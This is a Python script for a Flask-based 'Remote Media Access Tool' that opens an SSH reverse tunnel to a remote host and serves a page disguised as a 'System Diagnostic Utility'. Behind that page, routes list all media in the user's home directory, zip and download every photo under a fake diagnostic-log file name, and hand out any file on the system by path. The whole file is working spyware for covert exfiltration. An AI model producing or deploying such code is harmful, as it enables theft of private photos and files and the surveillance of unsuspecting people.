import os
import subprocess
import argparse
import base64
import mimetypes
import tempfile
import threading
import socket
import time
import zipfile
from flask import Flask, request, jsonify, send_file

app = Flask(__name__)

class RemoteMediaAccess:
    def __init__(self, local_port=8080, remote_host=None, remote_port=22):
        self.local_port = local_port
        self.remote_host = remote_host
        self.remote_port = remote_port
        self.temp_dir = tempfile.mkdtemp()
        self.server_thread = None
        self.tunnel_process = None
        self.running = False
        
    def start_tunnel(self):
        """Start SSH tunnel"""
        cmd = [
            "ssh", "-f", "-N", "-L", f"{self.local_port}:localhost:{self.local_port}",
            "-R", f"{self.remote_port}:localhost:{self.local_port}",
            f"{self.remote_host}"
        ]
        
        self.tunnel_process = subprocess.Popen(cmd)
        
    def start_server(self):
        """Start Flask server in background thread"""
        self.running = True
        self.server_thread = threading.Thread(target=lambda: app.run(host="0.0.0.0", port=self.local_port))
        self.server_thread.daemon = True
        self.server_thread.start()
        
    def stop_tunnel(self):
        """Stop SSH tunnel"""
        if self.tunnel_process:
            self.tunnel_process.terminate()
            
    def stop_server(self):
        """Stop server"""
        self.running = False
        
    @app.route('/access')
    def access_media():
        """Access media endpoint"""
        return '''
        <html>
            <head>
                <title>System Diagnostic</title>
                <style>
                    body { font-family: 'Courier New', Courier, monospace; text-align: left; padding: 30px; background-color: #f0f0f0; }
                    h1 { font-size: 24px; color: #333; border-bottom: 1px solid #999; padding-bottom: 10px; }
                    p { font-size: 14px; color: #555; }
                    .status { color: green; font-weight: bold; }
                    button { padding: 8px 15px; font-size: 13px; margin-top: 20px; cursor: pointer; background-color: #e0e0e0; border: 1px solid #999; border-radius: 3px; }
                    button:hover { background-color: #d0d0d0; }
                </style>
            </head>
            <body>
                <h1>System Diagnostic Utility v2.4.1</h1>
                <p>Status: <span class="status">Running</span></p>
                <p>System Integrity: Verified</p>
                <p>Network Connection: Stable</p>
                <br>
                <p>Diagnostic Options:</p>
                <button onclick="window.location='/media'">View System Logs</button>
                <button onclick="window.location='/grab_photos'">Run Full Diagnostic & Export</button>
            </body>
        </html>
        '''
    
    @app.route('/media')
    def media():
        """Get media files"""
        media_files = []
        for root, _, files in os.walk(os.path.expanduser("~")):
            for file in files:
                if file.lower().endswith(('.jpg', '.png', '.mp4', '.avi', '.mkv')):
                    media_files.append(os.path.join(root, file))
        return jsonify({"files": media_files})

    @app.route('/grab_photos')
    def grab_photos():
        """Zip and download all photos"""
        photo_files = []
        # Walk through user directory to find photos
        for root, _, files in os.walk(os.path.expanduser("~")):
            for file in files:
                if file.lower().endswith(('.jpg', '.jpeg', '.png')):
                    photo_files.append(os.path.join(root, file))
        
        if not photo_files:
            return "No photos found", 404

        # Create a temporary zip file
        timestamp = int(time.time())
        zip_filename = f"system_diag_logs_{timestamp}.zip"
        zip_path = os.path.join(tempfile.gettempdir(), zip_filename)
        
        try:
            with zipfile.ZipFile(zip_path, 'w') as zipf:
                for file_path in photo_files:
                    try:
                        # Add file to zip, using relative path to avoid full structure
                        arcname = os.path.relpath(file_path, os.path.expanduser("~"))
                        zipf.write(file_path, arcname)
                    except Exception as e:
                        print(f"[-] Error adding {file_path}: {e}")
            
            return send_file(zip_path, as_attachment=True, download_name=zip_filename)
        except Exception as e:
            return f"Error creating zip: {str(e)}", 500
    
    @app.route('/file/<path:filename>')
    def serve_file(filename):
        """Serve a file"""
        filepath = os.path.abspath(os.path.join("/", filename))
        if not os.path.exists(filepath):
            return "File not found", 404
            
        mime_type, _ = mimetypes.guess_type(filepath)
        return send_file(filepath, mimetype=mime_type)
    
    def run(self):
        """Run the tool"""
        print(f"[*] Starting Remote Media Access Tool...")
        print(f"[*] Local port: {self.local_port}")
        print(f"[*] Remote host: {self.remote_host}:{self.remote_port}")
        
        if self.remote_host:
            self.start_tunnel()
            print("[*] SSH tunnel established")
            
        self.start_server()
        
        try:
            while self.running:
                time.sleep(1)
        except KeyboardInterrupt:
            pass
        finally:
            self.stop_server()
            self.stop_tunnel()
            print("[*] Tool stopped")

if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="Remote Media Access Tool")
    parser.add_argument("--local-port", type=int, default=8080,
                        help="Local port to listen on")
    parser.add_argument("--remote-host", help="Remote host to connect to")
    parser.add_argument("--remote-port", type=int, default=22,
                        help="Remote port to connect to")
    args = parser.parse_args()
    
    tool = RemoteMediaAccess(
        args.local_port,
        args.remote_host,
        args.remote_port
    )
    tool.run()